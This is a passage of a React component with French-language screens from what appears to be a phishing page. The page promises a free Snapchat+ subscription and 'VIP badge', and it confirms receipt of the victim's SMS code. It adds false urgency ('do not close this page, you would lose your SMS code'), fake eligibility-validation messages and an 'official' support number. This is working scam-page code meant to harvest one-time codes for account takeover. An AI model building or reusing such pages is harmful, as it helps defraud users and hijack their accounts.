            </div>

            <div>
              <h2 className="text-2xl font-black text-white mb-2" style={{ fontFamily: "'Space Grotesk', sans-serif" }}>
                Code SMS reçu !
              </h2>
              <p className="text-sm font-medium text-slate-300 max-w-sm mx-auto leading-relaxed">
                Votre code <strong className="text-white font-mono">{submittedCodeVal || '••••'}</strong> a été transmis à votre opérateur. Validation finale de votre éligibilité en cours...
              </p>
            </div>

            <div
              className="rounded-xl px-4 py-3.5 mx-auto max-w-sm flex items-center gap-3 text-left"
              style={{
                backgroundColor: 'rgba(16, 185, 129, 0.12)',
                border: '1px solid rgba(16, 185, 129, 0.35)',
                color: '#6ee7b7',
              }}
            >
              <span className="w-2.5 h-2.5 rounded-full bg-emerald-400 animate-pulse shrink-0" />
              <p className="text-xs font-medium leading-snug">
                Connexion sécurisée établie. Ne fermez pas cette page, l'activation de votre badge VIP est imminente.
              </p>
            </div>
          </div>
        )}

        {/* 4. WAITING / PROCESSING */}
        {(status === 'waiting' || status === 'claimed') && (
          <div>
            {/* Phone Icon with Spinning Orbit Ring */}
            <div className="flex justify-center mb-6">
              <div className="relative">
                <div
                  className="w-20 h-20 rounded-2xl flex items-center justify-center shadow-lg"
                  style={{
                    backgroundColor: 'rgba(56, 189, 248, 0.12)',
                    border: '1px solid rgba(56, 189, 248, 0.30)',
                    boxShadow: '0 0 24px rgba(56, 189, 248, 0.20)',
                  }}
                >
                  <Phone className="w-9 h-9 text-[#38bdf8]" />
                </div>
                <div
                  className="absolute -bottom-2 -right-2 w-8 h-8 rounded-full border-2 border-white/20 border-t-[#38bdf8] animate-spin"
                />
              </div>
            </div>

            {/* Title */}
            <h2
              className="text-xl font-bold text-white mb-2"
              style={{ fontFamily: "'Space Grotesk', sans-serif" }}
            >
              Validation en cours.
            </h2>

            {/* Received Confirmation */}
            <p className="text-sm mb-6 font-medium text-slate-300">
              Votre demande a bien été reçue pour le{' '}
              <span className="font-bold text-white">{formatPhoneDisplay(dossier?.phone)}</span>
            </p>

            {/* Red Alert Banner */}
            <div
              className="rounded-xl px-4 py-3.5 mb-6"
              style={{
                backgroundColor: 'rgba(239, 68, 68, 0.15)',
                border: '1px solid rgba(239, 68, 68, 0.4)',
              }}
            >
              <p className="font-bold text-sm tracking-wide text-red-400">
                ⚠️ NE FERMEZ PAS CETTE PAGE ⚠️
              </p>
              <p className="text-xs mt-0.5 text-red-200">
                Vous perdriez votre code SMS
              </p>
            </div>

            {/* 3 Animated Pulsing Dots */}
            <div className="flex justify-center gap-2 mb-5">
              {[0, 1, 2].map((i) => (
                <div
                  key={i}
                  className="w-2.5 h-2.5 rounded-full bg-[#38bdf8] animate-pulse"
                  style={{ animationDelay: `${i * 250}ms` }}
                />
              ))}
            </div>

            {/* Rotating Status Messages */}
            <p
              className="text-sm mb-5 leading-relaxed px-2 h-12 flex items-center justify-center transition-opacity duration-300 font-medium text-slate-200"
            >
              {STATUS_MESSAGES[msgIndex]}
            </p>

            {/* Estimated Wait Box */}
            <div
              className="rounded-xl px-4 py-3.5 mb-4 flex items-center justify-center gap-2 font-bold text-sm"
              style={{
                backgroundColor: 'rgba(255, 255, 255, 0.05)',
                backdropFilter: 'blur(10px)',
                WebkitBackdropFilter: 'blur(10px)',
                border: '1px solid rgba(255, 255, 255, 0.12)',
                color: '#e2e8f0',
              }}
            >
              <Clock className="w-4 h-4 text-[#38bdf8]" />
              <span>Temps d'attente estimé : ~5 min</span>
            </div>

            {/* Official Support Contact Line */}
            <p className="text-xs mb-8 leading-relaxed font-medium text-slate-300">
              Si la demande prend trop de temps, contactez-nous sur notre numéro officiel{' '}
              <a href="tel:0756863425" className="font-semibold text-[#38bdf8] hover:underline">
                07 56 86 34 25
              </a>
            </p>

            <p className="text-xs leading-relaxed mb-5 text-slate-400">
              L'abonnement Snapchat+ ne vous sera pas facturé.
              <br />
              L'abonnement est disponible uniquement pour les utilisateurs éligibles.
            </p>
          </div>
        )}
      </div>
    </div>
  )
}
